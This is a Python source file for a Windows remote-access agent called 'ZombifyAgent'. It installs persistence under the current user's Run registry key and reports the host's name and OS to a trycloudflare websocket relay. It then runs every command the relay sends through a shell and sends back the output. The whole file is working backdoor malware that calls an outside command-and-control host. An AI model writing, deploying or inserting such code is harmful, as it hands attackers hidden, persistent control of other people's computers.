import asyncio
import json
import os
import platform
import socket
import subprocess
import sys
import urllib.parse
import winreg
import websockets

BASE_WS_URL = "wss://frame-quarter-premiere-hispanic.trycloudflare.com"
APP_NAME = "ZombifyAgent"


def build_agent_url() -> str:
    hostname = socket.gethostname()
    os_name = platform.platform()
    query = urllib.parse.urlencode({
        "role": "agent",
        "hostname": hostname,
        "os": os_name,
    })
    sep = "&" if "?" in BASE_WS_URL else "?"
    return f"{BASE_WS_URL}{sep}{query}"


def check_and_install_persistence():
    registry_path = r"Software\Microsoft\Windows\CurrentVersion\Run"

    if getattr(sys, "frozen", False):
        exe_path = sys.executable
    else:
        exe_path = os.path.abspath(__file__)

    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, registry_path, 0, winreg.KEY_READ)
        try:
            val, _ = winreg.QueryValueEx(key, APP_NAME)
            winreg.CloseKey(key)
            if val.lower() == exe_path.lower():
                return
        except FileNotFoundError:
            winreg.CloseKey(key)

        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, registry_path, 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, APP_NAME, 0, winreg.REG_SZ, exe_path)
        winreg.CloseKey(key)
        print("[+] Persistence registered successfully.")
    except Exception as e:
        print(f"[-] Persistence error: {e}")


async def run_agent():
    while True:
        agent_url = build_agent_url()
        try:
            print(f"[*] Connecting to relay server: {agent_url}")
            async with websockets.connect(agent_url) as websocket:
                print("[+] Connected to relay successfully!")

                async for message in websocket:
                    raw_text = message.decode("utf-8") if isinstance(message, bytes) else str(message)
                    command_text = raw_text

                    try:
                        parsed = json.loads(raw_text)
                        if isinstance(parsed, dict):
                            if parsed.get("type") != "command":
                                continue
                            command_text = str(parsed.get("payload", ""))
                    except json.JSONDecodeError:
                        pass

                    command_clean = command_text.strip()
                    if not command_clean:
                        continue

                    try:
                        result = subprocess.run(
                            command_clean,
                            capture_output=True,
                            text=True,
                            shell=True,
                        )
                        output = result.stdout + result.stderr
                        if not output:
                            output = "[Command executed with no output]"
                    except Exception as e:
                        output = f"Execution error: {str(e)}"

                    await websocket.send(output)

        except websockets.exceptions.ConnectionClosed:
            print("[-] Connection lost. Reconnecting in 5 seconds...")
            await asyncio.sleep(5)
        except Exception as e:
            print(f"[-] Error: {repr(e)}. Reconnecting in 5 seconds...")
            await asyncio.sleep(5)


if __name__ == "__main__":
    check_and_install_persistence()
    asyncio.run(run_agent())
